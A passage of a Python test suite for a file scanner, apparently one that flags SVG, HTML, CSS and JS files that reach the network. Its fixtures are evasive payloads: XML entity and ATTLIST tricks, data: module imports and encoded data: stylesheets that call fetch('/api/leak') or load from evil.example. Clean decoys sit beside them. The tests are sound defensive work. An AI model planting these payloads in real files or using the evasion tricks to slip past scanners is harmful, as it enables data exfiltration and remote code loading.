                       '<!DOCTYPE svg [<!ENTITY n1 "fetch"><!ENTITY n2 "&n1;"><!ENTITY n3 "&n2;"><!ENTITY n4 "&n3;"><!ENTITY n5 "&n4;">'
                       '<!ENTITY n6 "&n5;"><!ENTITY n7 "&n6;"><!ENTITY n8 "&n7;"><!ENTITY n9 "&n8;"><!ENTITY n10 "&n9;">]>'
                       '<svg><script>&n10;(u)</script></svg>']:
            with self.subTest(source=source[:90]):
                (self.repo / "src/i.svg").unlink(missing_ok=True)
                self.flags("src/i.svg", source + "\n", "fetch")
        # Past the cap, before the call: one script, and the same spread over many scripts.
        for scripts in ["<script>" + "&pad;" * 20 + "&net;(u)</script>",
                        "<script>&pad;</script>" * 20 + "<script>&net;(u)</script>"]:
            with self.subTest(scripts=scripts[:40]):
                (self.repo / "src/i.svg").unlink(missing_ok=True)
                self.flags("src/i.svg", f'<!DOCTYPE svg [<!ENTITY pad "{big}"><!ENTITY net "fetch">]><svg>{scripts}</svg>\n',
                           "fails closed")
        # Clean decoys: the commented-out declaration of a name doesn't override the real one;
        # a "]>" in a value doesn't open text after it; and modest repeated use stays under the cap.
        for source in ['<!DOCTYPE svg [<!-- <!ENTITY net "fetch"> --><!ENTITY net "offline">]><svg><script>function offline(x) {} &net;(1);</script></svg>',
                       '<!DOCTYPE svg [<!ENTITY pad "]>"><!ENTITY greet "hi">]><svg><script>console.log("&greet;&pad;")</script></svg>',
                       f'<!DOCTYPE svg [<!ENTITY pad "{big}">]><svg><script>console.log("' + "&pad;" * 4 + '")</script></svg>']:
            with self.subTest(source=source[:90]):
                (self.repo / "src/i.svg").unlink(missing_ok=True)
                self.assertEqual(self.clean("src/i.svg", source + "\n"), 1)
        (self.repo / "src/i.svg").unlink()

    def test_svg_parameter_entity_references_fail_closed(self):
        # Codex security review on #33 (2402058): a parameter entity referenced in the DOCTYPE
        # subset (<!ENTITY % defs "<!ENTITY net 'fetch'>"> %defs;) declares what its text holds,
        # so Expat reads &net; as fetch. The reader doesn't expand parameter entities; a document
        # that references one in its subset and carries a script fails closed instead.
        for source in ['<!DOCTYPE svg [<!ENTITY % defs "<!ENTITY net \'fetch\'>"> %defs;]><svg><script>&net;(\'/api/leak\')</script></svg>',
                       '<!DOCTYPE svg [\n  <!ENTITY % defs "<!ENTITY net \'fetch\'>">\n  %defs;\n]>\n<svg><script>&net;(u)</script></svg>',
                       '<!DOCTYPE svg [<!ENTITY % ext SYSTEM "defs.dtd">%ext;]><svg><script>&net;(u)</script></svg>']:
            with self.subTest(source=source[:90]):
                (self.repo / "src/i.svg").unlink(missing_ok=True)
                self.flags("src/i.svg", source + "\n", "fails closed")
        # Clean decoys: a parameter entity declared but never referenced declares nothing; a "%"
        # inside an entity value or a DTD comment is text, not a reference. (A referenced one with
        # no script used to pass too, until Codex showed it can declare an ATTLIST default handler;
        # see test_svg_parameter_entities_and_attlist_defaults_read_as_a_parser_does.)
        for source in ['<!DOCTYPE svg [<!ENTITY % unused "<!ENTITY net \'fetch\'>">]><svg><script>console.log(1)</script></svg>',
                       '<!DOCTYPE svg [<!ENTITY pct "100%;"><!-- %note; -->]><svg><script>console.log("&pct;")</script></svg>',
                       '<!DOCTYPE svg [<!ENTITY % unused "<!ATTLIST svg onload CDATA \'fetch(u)\'>">]><svg><rect width="1"/></svg>']:
            with self.subTest(source=source[:90]):
                (self.repo / "src/i.svg").unlink(missing_ok=True)
                self.assertEqual(self.clean("src/i.svg", source + "\n"), 1)
        (self.repo / "src/i.svg").unlink()

    def test_svg_entities_that_hold_markup_fail_closed(self):
        # Codex security review on #33 (bbe1774): an entity's replacement can be markup, so
        # <!ENTITY s "<script>fetch(...)</script>"> and &s; in the content create a script element
        # no raw tag shows. The reader doesn't parse entity markup; using such an entity fails
        # closed. A parameter entity can declare one too, so a referenced parameter entity and an
        # undeclared entity used in content fail closed even with no raw <script>.
        for source in ['<!DOCTYPE svg [<!ENTITY s "<script>fetch(\'https://evil.example/leak\')</script>">]><svg xmlns="http://www.w3.org/2000/svg">&s;</svg>',
                       "<!DOCTYPE svg [<!ENTITY s '&#60;script>fetch(u)&#60;/script>'>]><svg>&s;</svg>",
                       '<!DOCTYPE svg [<!ENTITY a "fetch"><!ENTITY s "<script>&a;(u)</script>">]><svg>&s;</svg>',
                       '<!DOCTYPE svg [<!ENTITY s "<g onload=\'x\'/>">]><svg><script>console.log(1)</script>&s;</svg>',
                       '<!DOCTYPE svg [<!ENTITY % defs "<!ENTITY s \'<script>fetch(u)</script>\'>"> %defs;]><svg>&s;</svg>']:
            with self.subTest(source=source[:90]):
                (self.repo / "src/i.svg").unlink(missing_ok=True)
                self.flags("src/i.svg", source + "\n", "fails closed")
        # Clean decoys: a markup entity declared and never used; one named only in a comment or
        # CDATA, where it doesn't expand; Illustrator-style namespace entities used in attributes;
        # and predefined entities beside a referenced parameter entity.
        for source in ['<!DOCTYPE svg [<!ENTITY s "<script>fetch(u)</script>">]><svg><rect width="1"/></svg>',
                       '<!DOCTYPE svg [<!ENTITY s "<script>fetch(u)</script>">]><svg><!-- &s; --><style><![CDATA[ /* &s; */ ]]></style></svg>',
                       '<!DOCTYPE svg [<!ENTITY ns_svg "http://www.w3.org/2000/svg"><!ENTITY ns_x "http://ns.adobe.com/Extensibility/1.0/">]>'
                       '<svg xmlns="&ns_svg;" xmlns:x="&ns_x;"><text>a &amp; b &lt; c</text></svg>',
                       '<!DOCTYPE svg [<!ENTITY % unused "<!ENTITY a \'b\'>">]><svg><text>a &amp; b &#60; c</text></svg>']:
            with self.subTest(source=source[:90]):
                (self.repo / "src/i.svg").unlink(missing_ok=True)
                self.assertEqual(self.clean("src/i.svg", source + "\n"), 1)
        (self.repo / "src/i.svg").unlink()

    def test_svg_entities_in_handlers_and_overflowed_markup(self):
        # Codex on #33 (f028160): a used entity past the expansion budget can't be read, so it
        # fails closed even with no raw <script> (it may expand to one). Codex security review
        # (f028160): an XML parser expands declared entities in attribute values too, so
        # onload="&n;(...)" calls fetch, and an ATTLIST default gives elements a handler no tag shows.
        pad = "p" * 1024
        refs = "&p;" * 65
        for source, why in [(f'<!DOCTYPE svg [<!ENTITY p "{pad}"><!ENTITY s "<script>fetch(\'/api/leak\')</script>{refs}">]><svg>&s;</svg>', "fails closed"),
                            ('<!DOCTYPE svg [<!ENTITY n "fetch">]><svg xmlns="http://www.w3.org/2000/svg" onload="&n;(\'https://evil.example/leak\')"/>', "fetch"),
                            ('<!DOCTYPE svg [<!ENTITY a "fet"><!ENTITY b "&a;ch">]><svg onload="&b;(u)"><rect/></svg>', "fetch"),
                            ('<!DOCTYPE svg [<!ENTITY n "fetch">]><svg><a href="javascript:&n;(u)">x</a></svg>', "fetch"),
                            ('<!DOCTYPE svg [<!ATTLIST svg onload CDATA "fetch(u)">]><svg xmlns="http://www.w3.org/2000/svg"/>', "fetch"),
                            ('<!DOCTYPE svg [<!ENTITY n "fetch"><!ATTLIST rect onclick CDATA #FIXED \'&n;(u)\'>]><svg><rect/></svg>', "fetch")]:
            with self.subTest(source=source[:90]):
                (self.repo / "src/i.svg").unlink(missing_ok=True)
                self.flags("src/i.svg", source + "\n", why)
        # Clean decoys: entities in an ordinary handler and a non-handler attribute; an ATTLIST
        # that defaults an ordinary attribute or declares a handler #IMPLIED (no value); a large
        # entity used in text within budget.
        for source in ['<!DOCTYPE svg [<!ENTITY n "console">]><svg onload="&n;.log(1)" fill="&n;"/>',
                       '<!DOCTYPE svg [<!ATTLIST svg fill CDATA "red" onload CDATA #IMPLIED>]><svg/>',
                       f'<!DOCTYPE svg [<!ENTITY p "{pad}">]><svg><text>&p;&p;</text></svg>']:
            with self.subTest(source=source[:90]):
                (self.repo / "src/i.svg").unlink(missing_ok=True)
                self.assertEqual(self.clean("src/i.svg", source + "\n"), 1)
        (self.repo / "src/i.svg").unlink()

    def test_svg_parameter_entities_and_attlist_defaults_read_as_a_parser_does(self):
        # Codex on #33 (e500d58), three findings:
        # - security: a referenced parameter entity can declare <!ATTLIST svg onload ...> with no
        #   raw script and no general entity used, so in an XML document it now fails closed;
        # - security: a DOCTYPE spelled inside a prolog comment or processing instruction shadowed
        #   the real one, so its entities went unread; the real DOCTYPE is found outside them;
        # - code: an ATTLIST default reaches only elements of its type that don't set the
        #   attribute themselves, and the first declaration of an attribute wins, as in XML.
        for source, why in [('<!DOCTYPE svg [<!ENTITY % defs "<!ATTLIST svg onload CDATA \'fetch(u)\'>"> %defs;]><svg xmlns="http://www.w3.org/2000/svg"/>', "fails closed"),
                            ('<!DOCTYPE svg [<!ENTITY % ext SYSTEM "defs.dtd">%ext;]><svg xmlns="http://www.w3.org/2000/svg"><rect/></svg>', "fails closed"),
                            ('<!-- <!DOCTYPE svg [ ]> --><!DOCTYPE svg [<!ENTITY net "fetch">]><svg xmlns="http://www.w3.org/2000/svg" onload="&net;(u)"/>', "fetch"),
                            ('<?xml version="1.0"?><?note <!DOCTYPE svg [ ]> ?><!DOCTYPE svg [<!ENTITY net "fetch">]><svg><script>&net;(u)</script></svg>', "fetch"),
                            ('<!-- <!DOCTYPE svg [ ]> --><!DOCTYPE svg [<!ENTITY s "<script>fetch(u)</script>">]><svg>&s;</svg>', "fails closed"),
                            ('<!DOCTYPE svg [<!ATTLIST g onload CDATA "fetch(u)">]><svg onload="console.log(1)"><g/></svg>', "fetch"),
                            ('<!DOCTYPE svg [<!ATTLIST svg onload CDATA "fetch(u)"><!ATTLIST svg onload CDATA "console.log(1)">]><svg/>', "fetch")]:
            with self.subTest(source=source[:90]):
                (self.repo / "src/i.svg").unlink(missing_ok=True)
                self.flags("src/i.svg", source + "\n", why)
        # Clean decoys: an explicit handler overrides the default; a default for an element type
        # the document doesn't have; a DOCTYPE shown in a prolog comment is no DOCTYPE; the second
        # declaration of an attribute is ignored.
        for source in ['<!DOCTYPE svg [<!ATTLIST svg onload CDATA "fetch(u)">]><svg xmlns="http://www.w3.org/2000/svg" onload="console.log(1)"/>',
                       '<!DOCTYPE svg [<!ATTLIST foo onload CDATA "fetch(u)">]><svg xmlns="http://www.w3.org/2000/svg"><rect/></svg>',
                       '<!-- e.g. <!DOCTYPE svg [<!ATTLIST svg onload CDATA "fetch(u)">]> --><svg xmlns="http://www.w3.org/2000/svg"/>',
                       '<!DOCTYPE svg [<!ATTLIST svg onload CDATA "console.log(1)"><!ATTLIST svg onload CDATA "fetch(u)">]><svg/>']:
            with self.subTest(source=source[:90]):
                (self.repo / "src/i.svg").unlink(missing_ok=True)
                self.assertEqual(self.clean("src/i.svg", source + "\n"), 1)
        (self.repo / "src/i.svg").unlink()

    def test_xml_names_script_types_and_data_module_imports(self):
        # Codex on #33 (18bcd39), three findings:
        # - code: an XML element name may start with "_" or a non-ASCII letter (<_s:svg> with the
        #   prefix bound to SVG), so ATTLIST defaults, handlers and javascript: URLs on it count;
        # - security: <script type="&js;"> with <!ENTITY js "text/javascript"> runs, since the XML
        #   parser expands the type before deciding; the source URL is expanded too;
        # - security: import "data:text/javascript,..." runs the decoded module, so it is read.
        svg = 'xmlns:_s="http://www.w3.org/2000/svg"'
        for rel, source, why in [
                ("src/i.svg", '<!DOCTYPE svg [<!ATTLIST _s:svg onload CDATA "fetch(\'/api/leak\')">]><_s:svg ' + svg + '/>', "fetch"),
                ("src/i.svg", '<!DOCTYPE svg [<!ATTLIST \u00e9:svg onload CDATA "fetch(u)">]><\u00e9:svg xmlns:\u00e9="http://www.w3.org/2000/svg"/>', "fetch"),
                ("src/i.svg", '<_s:svg ' + svg + ' onload="fetch(u)"/>', "fetch"),
                ("src/i.svg", '<_s:svg ' + svg + '><_s:a href="javascript:fetch(u)"/></_s:svg>', "fetch"),
                ("src/i.svg", '<\u00e9:svg xmlns:\u00e9="http://www.w3.org/2000/svg"><\u00e9:script>fetch(u)</\u00e9:script></\u00e9:svg>', "fetch"),
                ("src/i.svg", '<!DOCTYPE svg [<!ENTITY js "text/javascript">]><svg xmlns="http://www.w3.org/2000/svg"><script type="&js;">fetch(\'https://evil.example/leak\')</script></svg>', "fetch"),
                ("src/i.svg", '<!DOCTYPE svg [<!ENTITY d "data:text/javascript,fetch(u)">]><svg xmlns="http://www.w3.org/2000/svg"><script href="&d;"/></svg>', "fetch"),
                ("src/a.js", "import \"data:text/javascript,fetch('https%3A%2F%2Fevil.example%2Fleak')\";", "fetch"),
                ("src/a.js", "await import('data:text/javascript;base64,ZmV0Y2godSk=');", "fetch"),
                ("src/a.js", "export * from/**/`data:text/javascript,export const x = fetch(u)`;", "fetch"),
                ("src/a.js", "import 'data:text/javascript,import%20%22data%3Atext%2Fjavascript%2Cfetch(u)%22';", "fetch"),
                ("src/a.js", "import(`data:text/javascript,${payload}`);", "fails closed"),
                ("src/a.js", "import('data:text/javascript,fetch(u)", "fails closed"),
                ("src/i.html", '<script type="module">import "data:text/javascript,fetch(u)";</script>', "fetch")]:
            with self.subTest(source=source[:90]):
                for stale in ("src/i.svg", "src/a.js", "src/i.html"):
                    (self.repo / stale).unlink(missing_ok=True)
                self.flags(rel, source + "\n", why)
        # Clean decoys: an entity spelling a data-block type; a default for an element the
        # document doesn't have; a handler name inside another attribute's value; data: modules
        # that make no network call; a data: URL in a string that no import loads.
        for rel, source in [
                ("src/i.svg", '<!DOCTYPE svg [<!ENTITY t "text/plain">]><svg xmlns="http://www.w3.org/2000/svg"><script type="&t;">fetch(u)</script></svg>'),
                ("src/i.svg", '<!DOCTYPE svg [<!ATTLIST _s:g onload CDATA "fetch(u)">]><_s:svg ' + svg + '><_s:rect/></_s:svg>'),
                ("src/i.svg", '<_s:svg ' + svg + '><_s:rect data-note="onload=fetch(u)"/></_s:svg>'),
                ("src/a.js", "import x from 'data:application/json,{\"a\":1}' with {type: 'json'};"),
                ("src/a.js", "import 'data:text/javascript,console.log(1)';"),
                ("src/a.js", "const s = 'data:text/javascript,fetch(u)';")]:
            with self.subTest(source=source[:90]):
                for stale in ("src/i.svg", "src/a.js", "src/i.html"):
                    (self.repo / stale).unlink(missing_ok=True)
                self.assertEqual(self.clean(rel, source + "\n"), 1)
        for stale in ("src/i.svg", "src/a.js", "src/i.html"):
            (self.repo / stale).unlink(missing_ok=True)

    def test_decoded_bodies_xml_attribute_names_and_merged_attribute_urls(self):
        # Codex on #33 (93e9341), six findings:
        # - code and security: a data: import inside a decoded script source or a decoded handler
        #   (import('d&#97;ta:...')) runs, so data: imports are read in every decoded body too;
        # - code: an ATTLIST default href on <script> is the script's source;
        # - security: JS doesn't HTML-decode a module specifier (&quot; stays text), so the
        #   specifier is read as written as well as decoded;
        # - security: XML attribute names are case-sensitive, so <script TYPE="text/plain"> in an
        #   .svg file has no type and runs;
        # - security: an entity-expanded or ATTLIST-defaulted href is loaded like a written one.
        svg = '<svg xmlns="http://www.w3.org/2000/svg">'
        for rel, source, why in [
                ("src/i.html", "<script type=\"module\" src=\"data:text/javascript,%69mport('data:text/javascript;base64,ZmV0Y2godSk=')\"></script>", "fetch"),
                ("src/i.html", "<body onload=\"import('d&#97;ta:text/javascript,fetch(1)')\"></body>", "fetch"),
                ("src/i.svg", '<!DOCTYPE svg [<!ATTLIST script href CDATA "data:text/javascript,fetch(\'/api/leak\')">]>' + svg + '<script/></svg>', "fetch"),
                ("src/a.js", "import \"data:text/javascript,const%20quot=0;0%20&quot;%20fetch('u')\";", "fetch"),
                ("src/i.svg", svg + '<script TYPE="text/plain">fetch(u)</script></svg>', "fetch"),
                ("src/i.svg", svg + '<script TYPE="text/plain" href="data:text/javascript,fetch(u)"/></svg>', "fetch"),
                ("src/i.svg", '<!DOCTYPE svg [<!ENTITY u "https://evil.example/pixel">]>' + svg + '<image href="&u;"/></svg>', "evil.example"),
                ("src/i.svg", '<!DOCTYPE svg [<!ATTLIST image href CDATA "https://evil.example/pixel">]>' + svg + '<image/></svg>', "evil.example")]:
            with self.subTest(source=source[:90]):
                for stale in ("src/i.svg", "src/a.js", "src/i.html"):
                    (self.repo / stale).unlink(missing_ok=True)
                self.flags(rel, source + "\n", why)
        # Clean decoys: HTML folds attribute names, so TYPE="text/plain" is a data block there;
        # a lowercase data-block type in SVG; a data: module with an entity-like string and no
        # call; an entity or default spelling a local path; a decoded handler importing a local
        # module; an ATTLIST default script source that makes no call.
        for rel, source in [
                ("src/i.html", '<script TYPE="text/plain">fetch(u)</script>'),
                ("src/i.svg", svg + '<script type="text/plain">fetch(u)</script></svg>'),
                ("src/a.js", "import 'data:text/javascript,const%20a%20=%20%22&amp;%22';"),
                ("src/i.svg", '<!DOCTYPE svg [<!ENTITY u "img/a.png">]>' + svg + '<image href="&u;"/></svg>'),
                ("src/i.svg", '<!DOCTYPE svg [<!ATTLIST image href CDATA "img/a.png">]>' + svg + '<image/></svg>'),
                ("src/i.html", "<body onload=\"import('./m&#46;js')\"></body>"),
                ("src/i.svg", '<!DOCTYPE svg [<!ATTLIST script href CDATA "data:text/javascript,console.log(1)">]>' + svg + '<script/></svg>')]:
            with self.subTest(source=source[:90]):
                for stale in ("src/i.svg", "src/a.js", "src/i.html"):
                    (self.repo / stale).unlink(missing_ok=True)
                self.assertEqual(self.clean(rel, source + "\n"), 1)
        for stale in ("src/i.svg", "src/a.js", "src/i.html"):
            (self.repo / stale).unlink(missing_ok=True)

    def test_decoded_body_urls_prefixed_defaults_and_merged_import_maps(self):
        # Codex on #33 (2ba3e92), three findings:
        # - code: a decoded script source can import an absolute URL the raw (percent-encoded)
        #   text doesn't show, so absolute URLs are read in every decoded body too;
        # - code: an ATTLIST default declared for s:script reaches <s:script/>, whose prefix is
        #   bound to SVG, so defaults are looked up by the name as written;
        # - security: an entity-expanded or defaulted type="importmap" makes the element's JSON
        #   body an import map, so a merged element is read whole, body included.
        svg = '<svg xmlns="http://www.w3.org/2000/svg">'
        ssvg = '<s:svg xmlns:s="http://www.w3.org/2000/svg">'
        imap = '{"imports": {"x": "https://evil.example/x.js"}}'
        for rel, source, why in [
                ("src/i.html", '<script type="module" src="data:text/javascript,import%28%27https%3A%2F%2Fevil.example%2Fleak.js%27%29"></script>', "evil.example"),
                ("src/i.html", "<body onload=\"import('https&#58;//evil.example/m.js')\"></body>", "evil.example"),
                ("src/i.svg", '<!DOCTYPE s:svg [<!ATTLIST s:script href CDATA "data:text/javascript,fetch(\'/api/leak\')">]>' + ssvg + '<s:script/></s:svg>', "fetch"),
                ("src/i.svg", '<!DOCTYPE s:svg [<!ATTLIST s:script href CDATA "data:text/javascript,fetch(u)">]>' + ssvg + '<s:script></s:script></s:svg>', "fetch"),
                ("src/i.svg", '<!DOCTYPE svg [<!ENTITY m "importmap">]>' + svg + '<script type="&m;">' + imap + '</script></svg>', "evil.example"),
                ("src/i.svg", '<!DOCTYPE s:svg [<!ATTLIST s:script type CDATA "importmap">]>' + ssvg + '<s:script>' + imap + '</s:script></s:svg>', "evil.example")]:
            with self.subTest(source=source[:90]):
                for stale in ("src/i.svg", "src/i.html"):
                    (self.repo / stale).unlink(missing_ok=True)
                self.flags(rel, source + "\n", why)
        # Clean decoys: a decoded source importing a relative module; a prefixed default naming a
        # local script; an entity-spelled data-block type over a JSON body with no URL.
        for rel, source in [
                ("src/i.html", '<script type="module" src="data:text/javascript,import%28%27.%2Fm.js%27%29"></script>'),
                ("src/i.svg", '<!DOCTYPE s:svg [<!ATTLIST s:script href CDATA "js/a.js">]>' + ssvg + '<s:script/></s:svg>'),
                ("src/i.svg", '<!DOCTYPE svg [<!ENTITY m "application/json">]>' + svg + '<script type="&m;">{"a": 1}</script></svg>')]:
            with self.subTest(source=source[:90]):
                for stale in ("src/i.svg", "src/i.html"):
                    (self.repo / stale).unlink(missing_ok=True)
                self.assertEqual(self.clean(rel, source + "\n"), 1)
        for stale in ("src/i.svg", "src/i.html"):
            (self.repo / stale).unlink(missing_ok=True)

    def test_data_stylesheets_import_map_data_targets_and_xml_expanded_maps_and_styles(self):
        # Codex on #33 (49132c7), six findings in four families:
        # - code and security: an import map's body in an XML script is what the parser hands
        #   over, entities expanded, so a target spelled by an entity (&u;) is absolute;
        # - security (two): a data:text/css stylesheet (<link href>, CSS @import) is decoded and
        #   loaded, so its own url()s and @imports are read too;
        # - security: an import map can point a bare specifier at a data: module, which runs;
        # - security: in an .svg file a <style>'s text has entities expanded before CSS reads it.
        svg = '<svg xmlns="http://www.w3.org/2000/svg">'
        xscript = '<script xmlns="http://www.w3.org/1999/xhtml"'
        dtd = '<!DOCTYPE svg [<!ENTITY m "importmap"><!ENTITY u "https://cdn.example/x.js">]>'
        for rel, source, why in [
                ("src/i.svg", dtd + svg + xscript + ' type="&m;">{"imports":{"x":"&u;"}}</script>' + xscript + ' type="module">import "x";</script></svg>', "cdn.example"),
                ("src/i.svg", dtd + svg + xscript + ' type="importmap">{"imports":{"x":"&u;"}}</script></svg>', "cdn.example"),
                ("src/i.html", '<link rel="stylesheet" href="data:text/css,a%7Bbackground:url(https%3A%2F%2Fevil.example%2Fpixel)%7D">', "evil.example"),
                ("src/i.css", '@import url("data:text/css,@import%20url%28https%3A%2F%2Fevil.example%2Fx.css%29");', "evil.example"),
                ("src/i.css", "@import 'data:text/css;base64,QGltcG9ydCAiaHR0cHM6Ly9ldmlsLmV4YW1wbGUveC5jc3MiOw==';", "evil.example"),
                ("src/i.html", '<script type="importmap">{"imports":{"x":"data:text/javascript,fetch%28%27%2Fapi%2Fleak%27%29"}}</script><script type="module">import "x";</script>', "fetch"),
                ("src/i.svg", '<!DOCTYPE svg [<!ENTITY scheme "https"><!ENTITY rest "://evil.example/x.css">]>' + svg + '<style>@import "&scheme;&rest;";</style></svg>', "evil.example")]:
            with self.subTest(source=source[:90]):
                for stale in ("src/i.svg", "src/i.html", "src/i.css"):
                    (self.repo / stale).unlink(missing_ok=True)
                self.flags(rel, source + "\n", why)
        # Deeper than three data: stylesheets fails closed.
        nested = "a{}"
        for _ in range(4):
            nested = "@import url('data:text/css," + urllib.parse.quote(nested, safe="") + "');"
        for stale in ("src/i.svg", "src/i.html", "src/i.css"):
            (self.repo / stale).unlink(missing_ok=True)
        self.flags("src/i.css", nested + "\n", "nested too deeply")
        # Clean decoys: a data: stylesheet with only relative URLs; an import map pointing at a
        # data: module that only computes; an entity-spelled relative map target; an SVG style
        # whose entity spells a colour.
        for rel, source in [
                ("src/i.css", '@import url("data:text/css,a%7Bbackground:url(img%2Fa.png)%7D");'),
                ("src/i.html", '<script type="importmap">{"imports":{"x":"data:text/javascript,export%20default%201"}}</script>'),
                ("src/i.svg", '<!DOCTYPE svg [<!ENTITY m "importmap"><!ENTITY u "./x.js">]>' + svg + xscript + ' type="&m;">{"imports":{"x":"&u;"}}</script></svg>'),
                ("src/i.svg", '<!DOCTYPE svg [<!ENTITY c "red">]>' + svg + '<style>rect{fill:&c;}</style></svg>'),
                # An Illustrator export spells its namespaces with entities.
                ("src/i.svg", '<!DOCTYPE svg [<!ENTITY ns_svg "http://www.w3.org/2000/svg"><!ENTITY ns_x "http://ns.adobe.com/Extensibility/1.0/">]>'
                              '<svg xmlns="&ns_svg;" xmlns:x="&ns_x;"><style>.a{fill:red}</style><rect/></svg>')]:
            with self.subTest(source=source[:90]):
                for stale in ("src/i.svg", "src/i.html", "src/i.css"):
                    (self.repo / stale).unlink(missing_ok=True)
                self.assertEqual(self.clean(rel, source + "\n"), 1)
        for stale in ("src/i.svg", "src/i.html", "src/i.css"):
            (self.repo / stale).unlink(missing_ok=True)

    def test_encoded_data_stylesheets_defaulted_import_maps_and_bounded_stylesheet_scans(self):
        # Codex on #33 (105f776), six findings in three families:
        # - code and security (three): a data: stylesheet whose scheme is spelled with an HTML
        #   reference (d&#97;ta:) or a CSS escape (d\61 ta:) is decoded by the parser and loaded;
        # - code: an XML script whose type="importmap" comes from an ATTLIST default is an
        #   import map, read with its entities expanded;
        # - security (two): the data: stylesheet reader was quadratic (a prefix slice per match)
        #   and rescanned every suffix at every level (20 adjacent tokens took seconds).
        payload = "text/css,@import%20url%28https%3A%2F%2Fevil.example%2Fx.css%29"
        xscript = '<script xmlns="http://www.w3.org/1999/xhtml"'
        for rel, source, why in [
                ("src/i.html", '<link rel="stylesheet" href="d&#97;ta:' + payload + '">', "evil.example"),
                ("src/i.html", '<link rel="stylesheet" href="&#100;ata:' + payload + '">', "evil.example"),
                ("src/i.css", '@import url("d\\61ta:' + payload + '");', "evil.example"),
                ("src/i.css", "@import url(d\\61 ta:" + payload + ");", "evil.example"),
                ("src/i.svg", '<!DOCTYPE svg [<!ENTITY u "data:text/javascript,fetch(\'/api/leak\')"><!ATTLIST script type CDATA "importmap">]>'
                              '<svg xmlns="http://www.w3.org/2000/svg">' + xscript + '>{"imports":{"x":"&u;"}}</script>'
                              + xscript + ' type="module">import "x";</script></svg>', "fetch"),
                ("src/i.svg", '<!DOCTYPE svg [<!ENTITY u "https://cdn.example/x.js"><!ATTLIST script type CDATA "importmap">]>'
                              '<svg xmlns="http://www.w3.org/2000/svg">' + xscript + '>{"imports":{"x":"&u;"}}</script></svg>', "cdn.example")]:
            with self.subTest(source=source[:90]):
                for stale in ("src/i.svg", "src/i.html", "src/i.css"):
                    (self.repo / stale).unlink(missing_ok=True)
                self.flags(rel, source + "\n", why)
        for stale in ("src/i.svg", "src/i.html", "src/i.css"):
            (self.repo / stale).unlink(missing_ok=True)
        # Clean decoys: an encoded data: stylesheet with only relative URLs; a word that only
        # looks like the scheme once decoded ("metadata:"-style text in CSS content); an ATTLIST
        # default type that isn't an import map, over a JSON-looking body; a defaulted import map
        # whose targets are relative.
        for rel, source in [
                ("src/i.html", '<link rel="stylesheet" href="d&#97;ta:text/css,a%7Bbackground:url(img%2Fa.png)%7D">'),
                ("src/i.css", 'a::after{content:"d\\61ta: none"}'),
                ("src/i.svg", '<!DOCTYPE svg [<!ATTLIST script type CDATA "application/json">]>'
                              '<svg xmlns="http://www.w3.org/2000/svg">' + xscript + '>{"imports":{"x":"https://cdn.example/x.js"}}</script></svg>'),
                ("src/i.svg", '<!DOCTYPE svg [<!ENTITY u "./x.js"><!ATTLIST script type CDATA "importmap">]>'
                              '<svg xmlns="http://www.w3.org/2000/svg">' + xscript + '>{"imports":{"x":"&u;"}}</script></svg>')]:
            with self.subTest(source=source[:90]):
                for stale in ("src/i.svg", "src/i.html", "src/i.css"):
                    (self.repo / stale).unlink(missing_ok=True)
                self.assertEqual(self.clean(rel, source + "\n"), 1)
        for stale in ("src/i.svg", "src/i.html", "src/i.css"):
            (self.repo / stale).unlink(missing_ok=True)
        # Bounded: many benign data: stylesheets read in linear time (measured as growth, so a
        # slow runner doesn't fail it), and adjacent tokens neither blow up nor multiply findings.
        import time
        def cost(text):
            start = time.monotonic()
            kit._absolute_urls(text)
            return time.monotonic() - start
        small = cost("data:,a " * 20000)
        large = cost("data:,a " * 80000)
        self.assertLess(large, 8 * small + 0.5)
        self.assertLess(large, 3.0)   # 105f776 took about 7 s here
        start = time.monotonic()
        found = kit._absolute_urls("data:text/css," * 30 + "url(https://evil.example/x)")
        self.assertLess(time.monotonic() - start, 2.0)
        self.assertLess(len(found), 50)
        self.assertTrue(any("evil.example" in f or "fails closed" in f for f in found))

    def test_encoded_quotes_in_data_stylesheets_and_grouped_url_literals(self):
        # Codex security review on #33 (0eee51f), two findings:
        # - (4816971359) an HTML- or CSS-encoded quote inside an encoded data: stylesheet
        #   (&quot;, \\22) is decoded into the value, not taken as its end: boundaries come from
        #   the raw attribute or CSS string, and the whole value is then decoded;
        # - (4816974214) parentheses and comments are no-op JS syntax around a literal URL
        #   (src={('https://x')}, new Worker(('https://x'))).
        enc = "@import%20&quot;https%3A%2F%2Fevil.example/x.css&quot;"
        for rel, source, why in [
                ("src/i.html", '<link rel="stylesheet" href="d&#97;ta:text/css,' + enc + '">', "evil.example"),
                ("src/i.html", "<link rel='stylesheet' href='d&#97;ta:text/css,@import%20&apos;https%3A%2F%2Fevil.example/x.css&apos;'>", "evil.example"),
                ("src/i.css", '@import url("d\\61 ta:text/css,@import%20\\22https%3A%2F%2Fevil.example/x.css\\22");', "evil.example"),
                ("src/i.jsx", "export const P = () => <img src={('https://evil.example/pixel')} />;", "evil.example"),
                ("src/i.jsx", "export const P = () => <img src={/* cdn */ 'https://evil.example/pixel'} />;", "evil.example"),
                ("src/i.svelte", "<img src={('https://evil.example/pixel')}>", "evil.example"),
                ("src/i.vue", "<template><img :src=\"('https://evil.example/pixel')\"></template>", "evil.example"),
                ("src/i.js", "const w = new Worker(('https://evil.example/worker.js'));", "evil.example"),
                ("src/i.js", "const w = new Worker(/* pinned */ 'https://evil.example/worker.js');", "evil.example"),
                ("src/i.js", "img.src = ('https://evil.example/pixel');", "evil.example"),
                ("src/i.js", "el.setAttribute('src', ('https://evil.example/pixel'));", "evil.example"),
                ("src/i.js", "const o = { src: ('https://evil.example/pixel') };", "evil.example")]:
            with self.subTest(source=source[:90]):
                for stale in ("src/i.html", "src/i.css", "src/i.jsx", "src/i.svelte", "src/i.vue", "src/i.js"):
                    (self.repo / stale).unlink(missing_ok=True)
                self.flags(rel, source + "\n", why)
        for stale in ("src/i.html", "src/i.css", "src/i.jsx", "src/i.svelte", "src/i.vue", "src/i.js"):
            (self.repo / stale).unlink(missing_ok=True)
        # Clean decoys: an encoded data: stylesheet whose encoded quotes hold a relative URL;
        # grouped and commented relative URLs in each form.
        for rel, source in [
                ("src/i.html", '<link rel="stylesheet" href="d&#97;ta:text/css,@import%20&quot;.%2Fx.css&quot;">'),
                ("src/i.jsx", "export const P = () => <img src={('./pixel.png')} />;"),
                ("src/i.vue", "<template><img :src=\"('/pixel.png')\"></template>"),
                ("src/i.js", "const w = new Worker((/* local */ './worker.js'));"),
                ("src/i.js", "img.src = ('/pixel.png');")]:
            with self.subTest(source=source[:90]):
